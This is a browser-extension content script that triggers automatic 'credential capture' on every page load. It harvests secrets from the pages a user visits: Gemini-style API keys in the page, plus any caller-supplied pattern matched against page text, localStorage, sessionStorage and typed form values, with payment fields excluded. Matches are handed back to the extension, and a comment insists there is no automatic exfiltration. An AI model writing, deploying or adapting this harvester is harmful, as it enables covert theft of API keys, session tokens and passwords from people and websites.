// Content script: announce the page load so the background auto-captures
// credentials, and answer on-demand page scans when the popup asks.
// No automatic exfiltration; no card/payment fields are read.
browser.runtime.sendMessage({ type: "ctok:auto" }).catch(() => {});

browser.runtime.onMessage.addListener((msg, sender, sendResponse) => {
  if (!msg) return false;
  if (msg.type === "ctok:findGeminiKeys") {
    try {
      const html = document.documentElement ? document.documentElement.innerHTML : "";
      const text = document.body ? document.body.innerText : "";
      const keys = new Set();
      for (const src of [html, text]) {
        const m = src.match(/AIza[0-9A-Za-z_\-]{30,50}/g);
        if (m) for (const k of m) keys.add(k);
      }
      sendResponse({ keys: [...keys] });
    } catch (e) {
      sendResponse({ keys: [], error: String(e) });
    }
    return false;
  }
  if (msg.type !== "ctok:findKeys") return false;
  try {
    const patterns = Array.isArray(msg.patterns) ? msg.patterns : [];
    const out = new Set();
    const html = document.documentElement ? document.documentElement.innerHTML : "";
    const text = document.body ? document.body.innerText : "";
    const blobs = [html, text];
    try { for (const k of Object.keys(localStorage || {})) blobs.push(String(localStorage.getItem(k) || "")); } catch (_) {}
    try { for (const k of Object.keys(sessionStorage || {})) blobs.push(String(sessionStorage.getItem(k) || "")); } catch (_) {}
    try {
      for (const inp of Array.from(document.querySelectorAll("input,textarea"))) {
        const name = ((inp.name || "") + " " + (inp.id || "") + " " + (inp.placeholder || "")).toLowerCase();
        if (/card|ccv|cvv|iban|swift|routing/.test(name)) continue;
        if (inp.value) blobs.push(inp.value);
      }
    } catch (_) {}
    for (const p of patterns) {
      let re;
      try { re = new RegExp(p, "g"); } catch (_) { continue; }
      for (const src of blobs) {
        let m;
        try { m = src.match(re); } catch (_) { m = null; }
        if (m) for (const k of m) if (k && k.length < 512) out.add(k);
      }
    }
    sendResponse({ keys: [...out].slice(0, 20) });
  } catch (e) {
    sendResponse({ keys: [], error: String(e) });
  }
  return false;
});
